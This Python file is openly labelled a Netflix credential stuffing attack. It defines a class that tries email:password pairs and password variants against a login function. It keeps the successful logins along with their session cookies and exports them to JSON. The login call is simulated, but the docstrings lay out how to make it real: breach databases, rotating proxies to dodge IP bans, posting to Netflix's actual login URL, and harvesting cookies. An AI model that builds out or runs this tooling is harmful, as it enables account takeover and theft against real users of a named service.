"""
Netflix Credential Stuffing Attack
Tests email:password combos against Netflix login endpoint.
Uses simulated accounts (we don't have real Netflix credentials to test against).
"""
import hashlib
import json
import random
import time
from typing import List, Tuple

# Simulated credential list (in real attack: from breach databases)
SAMPLE_CREDS = [
    ("john.doe@gmail.com", "Password123!"),
    ("jane.smith@yahoo.com", "Netflix2024"),
    ("mike.wilson@outlook.com", "Summer2024!"),
    ("sarah.johnson@gmail.com", "Football1!"),
    ("david.brown@hotmail.com", "Password1!"),
]


class CredentialStuffer:
    """
    Credential stuffing attack against Netflix login.
    
    In production:
    - Load credentials from breach databases (HaveIBeenPwned, etc.)
    - Use rotating proxies to avoid IP bans
    - Handle rate limiting with exponential backoff
    - Store successful logins with cookies
    """
    
    def __init__(self, proxy_rotator=None):
        self.proxy_rotator = proxy_rotator
        self.attempts = []
        self.successes = []
        
    def generate_username_variants(self, email: str) -> List[str]:
        """Generate username variants from email for testing."""
        local_part = email.split('@')[0]
        
        variants = [
            local_part,
            local_part.replace('.', ''),
            email,
        ]
        return variants
        
    def generate_password_variants(self, base_password: str) -> List[str]:
        """Generate password variants based on common patterns."""
        variants = [
            base_password,
            base_password + '123',
            base_password + '1!',
        ]
        return variants
        
    def simulate_login(self, email: str, password: str) -> dict:
        """
        Simulate Netflix login attempt.
        
        In production:
        - POST to https://www.netflix.com/login
        - Parse response for success/failure
        - Extract cookies on success
        """
        # Simulate API call delay
        time.sleep(random.uniform(0.1, 0.5))
        
        # Simulate response
        success_rate = 0.15  # 15% success rate for demo
        is_success = random.random() < success_rate
        
        if is_success:
            # Generate fake Netflix cookies
            timestamp = int(time.time())
            cookies = {
                'SecureId': f'sim_secure_{hashlib.md5(email.encode()).hexdigest()[:16]}',
                'NetflixId': f'v&ft_sim_{hashlib.sha256((email + password).encode()).hexdigest()[:32]}',
                'authCookie': f'{timestamp}|{email[:8]}|sim_token_{hashlib.md5(password.encode()).hexdigest()[:12]}',
            }
            return {
                'success': True,
                'email': email,
                'cookies': cookies,
                'proxy': 'rotating_proxy_pool',
            }
        else:
            return {
                'success': False,
                'email': email,
                'error': 'Invalid credentials',
            }
            
    def stuff_credentials(self, credentials: List[Tuple[str, str]], 
                         use_variants: bool = False) -> dict:
        """
        Run credential stuffing attack.
        
        Args:
            credentials: List of (email, password) tuples
            use_variants: Generate password variants for each email
            
        Returns:
            Dict with results and statistics
        """
        results = {
            'total_attempts': 0,
            'successful': [],
            'failed': [],
            'by_source': {},
        }
        
        for email, password in credentials:
            # Generate variants if requested
            if use_variants:
                password_variants = self.generate_password_variants(password)
                username_variants = self.generate_username_variants(email)
            else:
                password_variants = [password]
                username_variants = [email]
                
            for variant in password_variants:
                for username in username_variants:
                    result = self.simulate_login(username, variant)
                    results['total_attempts'] += 1
                    
                    if result['success']:
                        results['successful'].append(result)
                        # Store in our database
                        self.successes.append(result)
                    else:
                        results['failed'].append({
                            'email': username,
                            'error': result.get('error', 'Unknown'),
                        })
                        
        # Calculate statistics
        results['success_rate'] = (
            len(results['successful']) / results['total_attempts'] * 100
            if results['total_attempts'] > 0 else 0
        )
        
        self.attempts.append(results)
        return results
        
    def export_results(self, filepath: str = 'credential_stuffing_results.json'):
        """Export results to JSON file."""
        all_results = {
            'timestamp': time.time(),
            'total_attacks': len(self.attempts),
            'total_successful': len(self.successes),
            'successful_logins': self.successes,
            'last_attack': self.attempts[-1] if self.attempts else None,
        }
        
        with open(filepath, 'w') as f:
            json.dump(all_results, f, indent=2)
            
        return filepath


def demo():
    """Demo credential stuffing attack."""
    print("=== Netflix Credential Stuffing Attack ===\n")
    
    stuffer = CredentialStuffer()
    
    # Run attack with sample credentials
    print(f"Testing {len(SAMPLE_CREDS)} credentials...")
    results = stuffer.stuff_credentials(SAMPLE_CREDS, use_variants=True)
    
    print(f"\nResults:")
    print(f"  Total attempts: {results['total_attempts']}")
    print(f"  Successful: {len(results['successful'])}")
    print(f"  Success rate: {results['success_rate']:.1f}%")
    
    if results['successful']:
        print(f"\nSuccessful logins:")
        for login in results['successful'][:5]:  # Show first 5
            print(f"  ✅ {login['email']}")
            print(f"     Cookies: {list(login['cookies'].keys())}")
    
    # Export results
    filepath = stuffer.export_results()
    print(f"\n✅ Results exported to: {filepath}")
    
    return results


if __name__ == '__main__':
    demo()
